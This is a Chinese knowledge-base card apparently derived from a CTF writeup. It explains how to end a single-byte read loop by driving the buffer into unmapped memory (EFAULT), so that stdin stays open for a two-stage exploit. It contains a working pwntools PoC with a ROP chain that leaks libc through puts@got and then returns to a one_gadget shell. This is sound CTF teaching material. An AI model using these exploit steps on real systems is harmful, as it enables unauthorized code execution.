---
id: binary-pwn-stack-read-efault-unwritable-buffer-exit-loop-two-stage-leak-rop
title: read 循环只认返回值 0/-1：让 read 写到不可写地址返回 -1(EFAULT) 结束循环而不 shutdown stdin，保留第二轮输入做泄露 + ret2one_gadget
type: scenario
domain: binary
path: binary/pwn/stack
technique: read-efault-unwritable-buffer-exit-loop-two-stage-rop
tags:
- pwn
- stack
- rop
- read
- efault
- eof
- two-stage
- one-gadget
- ctf
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1391
  verified_at: '2026-12-19T18:49:32+08:00'
  notes: 已对照原文核对：read_str 单字节 read 循环（返回 0 break；-1 且 errno 非 11/4 则 return）、size=0 触发栈溢出、用不可写地址 read 返回 -1(EFAULT) 结束循环保留 stdin、第一轮 cyclic(56)+pop rdi(0x400c53)+puts@got(0x602020)+puts@plt(0x4008e0)+main(0x400afc)、第二轮 libc_base+0x4f322、补发 '0'*0x1000/'ls;' 均与原文 EXP 一致。dedup 仅 related 无重复。
url: /docs/binary/pwn/stack/binary-pwn-stack-read-efault-unwritable-buffer-exit-loop-two-stage-leak-rop/
draft: false
kb_aliases:
- read EFAULT 退出循环
- read 返回 -1 结束循环
- 不用 shutdown 保留 stdin
- 不可写地址 read
- 两阶段栈溢出
- read 循环 EFAULT 绕过 EOF
---

## 一句话结论

栈溢出题里 `read` 逐字节循环常以 `read()==0`（EOF）退出——但 EOF 要靠 shutdown 写端制造，之后 stdin 就再也读不了第二轮。若循环对 `read()==-1` 也退出（非 EAGAIN/EINTR 的 errno 直接 return），就可以持续喂数据让 `buf` 写穿到不可写/未映射地址，使 `read` 返回 `-1`（EFAULT=14）而结束循环：**stdin 仍可用**——第一轮 ROP `puts(put@got)` 泄 libc 再回 main，第二轮才正常打 one_gadget。

## 原理

- 原文程序：`scanf("%d", &size)` 后 `std::string::resize(&s, size)`（`0 <= size <= 256`），再 `read_str(s.c_str())`：

```c
ssize_t read_str(char *s) {
  buf = s;
  while (1) {
    result = read(0, buf, 1);          // 每次只读 1 字节
    if (!result) break;                 // read 返回 0 → EOF → 退出循环
    if (result == -1) {
      if (*__errno_location() != 11) {  // 不是 EAGAIN
        if (*__errno_location() != 4)   // 不是 EINTR
          return result;                // 其它 errno → return 退出函数
      }
    } else ++buf;                       // 成功 → buf 前进 1 字节
  }
  return result;
}
```

- `read_str` 完全没用 `size`：输入 size=0 → `resize(0)` 后用 `c_str()` 的小缓冲区起手，循环无上限写 → 栈溢出（无 canary）。
- **问题**：要停住单字节读循环，常规做法是 `p.shutdown('send')` 制造 EOF（read 返回 0）——但此后 stdin 也读不了：拿不到 libc 也没法第二轮。
- **利用 -1 出口**：`read(0, buf, 1)` 的目标 `buf` 不可写/未映射时系统调用返回 `-1`，`errno = EFAULT(14)`。`buf` 每成功读 1 字节加 1 并一直往上走，持续喂数据让它跨出可写栈区（碰到未映射页）→ `read` 返回 -1 → 走 `errno != 11 && errno != 4 → return` 退出循环，**stdin 仍开着**。
- 退出后函数返回，返回地址已被 ROP 覆盖：第一轮 `pop rdi; ret` + GOT 地址 + `puts@plt` + 返回 main（原文 puts plt `0x4008e0`、返回地址 `0x400afc`）→ 泄 puts 的 libc 地址算 libc base；回 main 进入第二轮再溢出一次，返回地址写 `libc_base + 0x4f322`（one_gadget，libc 2.27）。
- 原文脚本持续收不到泄露时补发 `'0'*0x1000`（第二次是 `'ls;' + '\x00'*0x1000`），就是继续把 `buf` 推向不可写区直到 EFAULT 触发返回。

## 触发条件

- 程序有单字节 `read` 循环，且对 `read()==-1`（非 EAGAIN/EINTR 的 errno）会 return/退出循环。
- 循环长度不受输入 size 限制（或可溢出），且无 canary（原文）。
- 需要在同一连接里两阶段：先泄露（libc）再二次溢出（不能 shutdown 关闭 stdin）。

## 利用步骤

1. 输入 size=0 触发 `resize(0)`；确认 `read_str` 忽略 size → 可栈溢出。
2. 第一轮 payload：`cyclic(56)` 到返回地址 + `pop rdi; ret` + `puts@got` + `puts@plt` + `main`。
3. 发出 payload 后反复 `rl(timeout=1)`，没收到泄露就补发 `'0'*0x1000`：把 `buf` 顶出可写区触发 read 返回 -1(EFAULT) → 循环 return → 执行 ROP → puts 输出 libc 地址。
4. `libc_base = u64(leak.ljust(8, '\0')) - puts_offset`。
5. 看到 `size:` 提示（main 重入）→ 再发 size=0 → 发 `'a'*56 + p64(libc_base + 0x4f322)`；继续喂 `'ls;'+'\0'*0x1000` 触发 EFAULT 退出循环 → one_gadget → shell。

## PoC

```python
payload = cyclic(56)                 # 覆盖到返回地址
payload += p64(0x400c53)             # pop rdi ; ret
payload += p64(0x602020)             # puts@got
payload += p64(0x4008e0)             # puts@plt
payload += p64(0x400afc)             # 返回 main
p.s(payload)

while True:
    libc_addr = p.rl(timeout=1).strip()
    if len(libc_addr) > 4:
        break
    p.s('0' * 0x1000)                # 继续把 buf 顶向不可写区，触发 read 返回 -1(EFAULT)

libc_addr = u64(libc_addr.ljust(8, '\x00'))
libc_base = libc_addr - libc.symbols['puts']

p.ru('size:'); p.sl(str(0))          # 第二轮
p.ru('code: ')
p.sl('a' * 56 + p64(libc_base + 0x4f322))   # one_gadget

for i in range(3):
    if len(p.rl(timeout=1)) > 4:
        break
    p.s('ls;' + '\x00' * 0x1000)
p.irt()
```

## 变体与关联

- 判断 `read` 是否退出循环时除返回 0/EOF 外，可用的“假 EOF”errno：EFAULT（目标不可写，本卡）、EBADF（关掉 fd 0，需能先 close(0)）等；EINTR/EAGAIN 会被循环吞掉不能终止。
- 若循环只判断 `result == 0`（如 `while (read(0, buf, 1) > 0)` 里把 -1 当继续），这招失效，只能 shutdown 写端或改为一次大 read。
- 若程序并没有 size 参与的长度限制但提供了额外的一次 `read`（如 readn），也可把“泄露 + 二次读”安排进同一 payload；本卡的两阶段核心在于保留 stdin。

## 检测与防御

- （CTF 出题/修复视角）`read` 循环应按 `size` 限制总读取长度；错误分支对 EFAULT/其它 errno 不应简单 return 到被覆盖的栈帧路径；开启 stack canary / PIE；避免把 `size` 校验后又不传入读取函数。
- 防护：Full RELRO 防止 GOT 泄露被直接覆写（原文仍需 puts 泄 libc，说明 GOT 可读）；静态审计中关注 `read` 返回值处理与长度参数脱节。
